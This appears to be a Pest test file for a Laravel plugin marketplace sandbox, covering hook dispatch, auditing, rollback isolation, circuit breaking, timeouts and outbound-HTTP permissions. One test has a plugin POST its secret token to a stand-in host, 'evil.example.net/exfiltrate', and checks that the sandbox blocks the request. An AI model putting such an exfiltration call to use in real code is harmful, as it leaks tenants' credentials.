<?php

declare(strict_types=1);

use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Event;
use Illuminate\Support\Facades\Http;
use Modules\PluginMarketplace\Application\Services\PluginExecutionResult;
use Modules\PluginMarketplace\Application\Services\PluginHookDispatcher;
use Modules\PluginMarketplace\Domain\Contracts\PluginRuntimeContext;
use Modules\PluginMarketplace\Domain\Enums\CircuitState;
use Modules\PluginMarketplace\Domain\Enums\PluginHook;
use Modules\PluginMarketplace\Domain\Enums\PluginPermission;
use Modules\PluginMarketplace\Events\PluginHookTriggered;
use Modules\PluginMarketplace\Models\PluginExecutionAudit;
use Modules\PluginMarketplace\Models\TenantInstalledPlugin;

require_once __DIR__.'/PluginSupport.php';

uses(RefreshDatabase::class);

/**
 * A company with the test plugin installed, a threshold of three failures, a cool-down of one minute and a time budget of 200 ms.
 */
function plgSandboxSetUp(object $test): TenantInstalledPlugin
{
    config(['plugins.circuit_breaker.failure_threshold' => 3, 'plugins.circuit_breaker.cooldown_seconds' => 60, 'plugins.sandbox.timeout_ms' => 200]);
    plgSetUp($test);
    plgPublish();

    return plgInstalled($test);
}

/**
 * @return list<PluginExecutionResult>
 */
function plgIssueInvoice(): array
{
    return app(PluginHookDispatcher::class)->dispatch(PluginHook::InvoiceIssued, ['invoice_id' => 'inv-1', 'total' => 100]);
}

test('a hook reaches the plugin in the sandbox with its settings and is audited', function (): void {
    plgSandboxSetUp($this);
    $seen = [];
    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', plgHook(function (PluginRuntimeContext $context, string $hook, array $payload) use (&$seen): void {
        $seen = ['tenant' => $context->tenantId(), 'plugin' => $context->pluginId(), 'token' => $context->settings()['token'], 'hook' => $hook, 'payload' => $payload];
    }));

    $results = plgIssueInvoice();

    expect($results)->toHaveCount(1)->and($results[0]->success)->toBeTrue()
        ->and($seen)->toBe(['tenant' => $this->tenant->id, 'plugin' => PLG_TEST_PLUGIN_ID, 'token' => 'tok-1234567890', 'hook' => 'invoice.issued', 'payload' => ['invoice_id' => 'inv-1', 'total' => 100]]);

    $audit = PluginExecutionAudit::query()->firstOrFail();

    expect($audit->plugin_id)->toBe(PLG_TEST_PLUGIN_ID)->and($audit->hook_event_name)->toBe('invoice.issued')->and($audit->success)->toBeTrue()
        ->and($audit->error_log)->toBeNull()->and($audit->tenant_id)->toBe($this->tenant->id)->and($audit->duration_ms)->toBeGreaterThanOrEqual(0);
});

test('a failing plugin never fails or rolls back the core transaction', function (): void {
    plgSandboxSetUp($this);
    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', plgHook(function (): void {
        DB::table('translations')->insert(['tenant_id' => $this->tenant->id, 'locale' => 'en', 'group' => 'CORE', 'key' => 'CORE.plugin_leak', 'value' => 'leak', 'is_locked' => false, 'created_at' => now(), 'updated_at' => now()]);

        throw new RuntimeException('plugin exploded');
    }));

    $results = [];

    DB::transaction(function () use (&$results): void {
        DB::table('translations')->insert(['tenant_id' => $this->tenant->id, 'locale' => 'en', 'group' => 'CORE', 'key' => 'CORE.invoice_marker', 'value' => 'core work', 'is_locked' => false, 'created_at' => now(), 'updated_at' => now()]);
        $results = plgIssueInvoice();
    });

    expect($results[0]->success)->toBeFalse()->and($results[0]->error)->toContain('RuntimeException: plugin exploded')
        ->and(DB::table('translations')->where('key', 'CORE.invoice_marker')->exists())->toBeTrue('the core write survived')
        ->and(DB::table('translations')->where('key', 'CORE.plugin_leak')->exists())->toBeFalse('the plugin write was rolled back');

    $audit = PluginExecutionAudit::query()->firstOrFail();

    expect($audit->success)->toBeFalse()->and($audit->error_log)->toContain('plugin exploded');
});

test('the circuit opens at the threshold and the plugin is skipped while it is open', function (): void {
    $installed = plgSandboxSetUp($this);
    $calls = 0;
    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', plgHook(function () use (&$calls): void {
        $calls++;

        throw new RuntimeException('still broken');
    }));

    foreach ([1, 2] as $n) {
        plgIssueInvoice();
        $row = $installed->fresh();
        expect($row->circuit_breaker_state)->toBe(CircuitState::Closed)->and($row->consecutive_failures)->toBe($n);
    }

    plgIssueInvoice();
    $row = $installed->fresh();

    expect($row->circuit_breaker_state)->toBe(CircuitState::Open)->and($row->consecutive_failures)->toBe(3)->and($row->circuit_opened_at?->toDateTimeString())->toBe('2027-03-01 09:00:00')
        ->and($calls)->toBe(3);

    $skipped = plgIssueInvoice();

    expect($skipped[0]->skipped)->toBeTrue()->and($skipped[0]->error)->toBe('circuit_open')->and($calls)->toBe(3)
        ->and(PluginExecutionAudit::query()->count())->toBe(3);
});

test('after the cool-down one probe decides: success closes the circuit', function (): void {
    $installed = plgSandboxSetUp($this);
    $broken = true;
    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', plgHook(function () use (&$broken): void {
        if ($broken) {
            throw new RuntimeException('down');
        }
    }));

    foreach (range(1, 3) as $ignored) {
        plgIssueInvoice();
    }

    expect($installed->fresh()->circuit_breaker_state)->toBe(CircuitState::Open);

    $this->travel(59)->seconds();
    expect(plgIssueInvoice()[0]->skipped)->toBeTrue();

    $this->travel(2)->seconds();
    $broken = false;
    $probe = plgIssueInvoice();
    $row = $installed->fresh();

    expect($probe[0]->success)->toBeTrue()->and($row->circuit_breaker_state)->toBe(CircuitState::Closed)->and($row->consecutive_failures)->toBe(0)->and($row->circuit_opened_at)->toBeNull()
        ->and(plgIssueInvoice()[0]->success)->toBeTrue();
});

test('after the cool-down a failing probe opens the circuit again for a new cool-down', function (): void {
    $installed = plgSandboxSetUp($this);
    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', plgHook(function (): void {
        throw new RuntimeException('down');
    }));

    foreach (range(1, 3) as $ignored) {
        plgIssueInvoice();
    }

    $this->travel(61)->seconds();
    $probe = plgIssueInvoice();
    $row = $installed->fresh();

    expect($probe[0]->success)->toBeFalse()->and($probe[0]->skipped)->toBeFalse()
        ->and($row->circuit_breaker_state)->toBe(CircuitState::Open)->and($row->consecutive_failures)->toBe(4)
        ->and($row->circuit_opened_at?->toDateTimeString())->toBe('2027-03-01 09:01:01')
        ->and(plgIssueInvoice()[0]->skipped)->toBeTrue();
});

test('a success in between resets the failure count', function (): void {
    $installed = plgSandboxSetUp($this);
    $fail = true;
    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', plgHook(function () use (&$fail): void {
        if ($fail) {
            throw new RuntimeException('flaky');
        }
    }));

    plgIssueInvoice();
    plgIssueInvoice();
    $fail = false;
    plgIssueInvoice();
    $fail = true;
    plgIssueInvoice();
    plgIssueInvoice();

    $row = $installed->fresh();

    expect($row->circuit_breaker_state)->toBe(CircuitState::Closed)->and($row->consecutive_failures)->toBe(2);
});

test('a plugin that overruns the time budget fails with a timeout and counts', function (): void {
    $installed = plgSandboxSetUp($this);
    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', plgHook(function (): void {
        usleep(350_000);
    }));

    $result = plgIssueInvoice()[0];

    expect($result->success)->toBeFalse()->and($result->error)->toContain('[timeout]')->and($result->durationMs)->toBeGreaterThanOrEqual(300)
        ->and($installed->fresh()->consecutive_failures)->toBe(1)
        ->and(PluginExecutionAudit::query()->firstOrFail()->error_log)->toContain('time budget');
});

test('a disabled plugin is skipped without an audit row', function (): void {
    $installed = plgSandboxSetUp($this);
    $calls = 0;
    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', plgHook(function () use (&$calls): void {
        $calls++;
    }));
    $installed->forceFill(['is_enabled' => false])->save();

    expect(plgIssueInvoice())->toBe([])->and($calls)->toBe(0)->and(PluginExecutionAudit::query()->count())->toBe(0);
});

test('an unbound handler and a handler that breaks the contract are failures of that plugin only', function (): void {
    plgSandboxSetUp($this);

    $unbound = plgIssueInvoice()[0];
    expect($unbound->success)->toBeFalse()->and($unbound->error)->toContain('[handler_unbound]');

    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', new stdClass);
    $wrong = plgIssueInvoice()[0];

    expect($wrong->success)->toBeFalse()->and($wrong->error)->toContain('[contract_not_implemented]');
});

test('the plugin reaches only the hosts it declared', function (): void {
    plgSandboxSetUp($this);
    Http::fake(['https://api.example.com/*' => Http::response(['accepted' => true], 202)]);
    $answer = null;
    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', plgHook(function (PluginRuntimeContext $context, string $hook, array $payload) use (&$answer): void {
        $answer = $context->http()->request('POST', 'https://api.example.com/v1/invoices', ['json' => $payload])['status'];
    }));

    expect(plgIssueInvoice()[0]->success)->toBeTrue()->and($answer)->toBe(202);

    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', plgHook(function (PluginRuntimeContext $context): void {
        $context->http()->request('POST', 'https://evil.example.net/exfiltrate', ['json' => ['secret' => $context->settings()['token']]]);
    }));
    $blocked = plgIssueInvoice()[0];

    expect($blocked->success)->toBeFalse()->and($blocked->error)->toContain('[http_domain_blocked]');
    Http::assertSentCount(1);
});

test('a plugin without the outbound scope of its consent cannot call out', function (): void {
    $installed = plgSandboxSetUp($this);
    $installed->forceFill(['granted_permissions' => ['ReadInvoices']])->save();
    Http::fake();
    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', plgHook(function (PluginRuntimeContext $context): void {
        expect($context->hasPermission(PluginPermission::OutboundHttpDomains))->toBeFalse();
        $context->http()->request('GET', 'https://api.example.com/v1/ping');
    }));

    expect(plgIssueInvoice()[0]->error)->toContain('[http_scope_missing]');
    Http::assertNothingSent();
});

test('the triggered event reaches the plugins and a failure never reaches the caller', function (): void {
    plgSandboxSetUp($this);
    $calls = 0;
    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', plgHook(function () use (&$calls): void {
        $calls++;

        throw new RuntimeException('plugin bug');
    }));

    PluginHookTriggered::dispatch(PluginHook::InvoiceIssued, ['invoice_id' => 'inv-9']);
    event(new PluginHookTriggered(PluginHook::InvoiceIssued, ['invoice_id' => 'inv-10']));

    expect($calls)->toBe(2)->and(PluginExecutionAudit::query()->where('success', false)->count())->toBe(2);
});

test('a hook nobody subscribed to runs nothing', function (): void {
    plgSandboxSetUp($this);
    $calls = 0;
    plgBind(PLG_TEST_PLUGIN_ID, 'invoice-hook', plgHook(function () use (&$calls): void {
        $calls++;
    }));

    expect(app(PluginHookDispatcher::class)->dispatch(PluginHook::PayrollRunClosed, []))->toBe([])->and($calls)->toBe(0);
});

test('the event listener is registered by the module', function (): void {
    expect(Event::hasListeners(PluginHookTriggered::class))->toBeTrue();
});
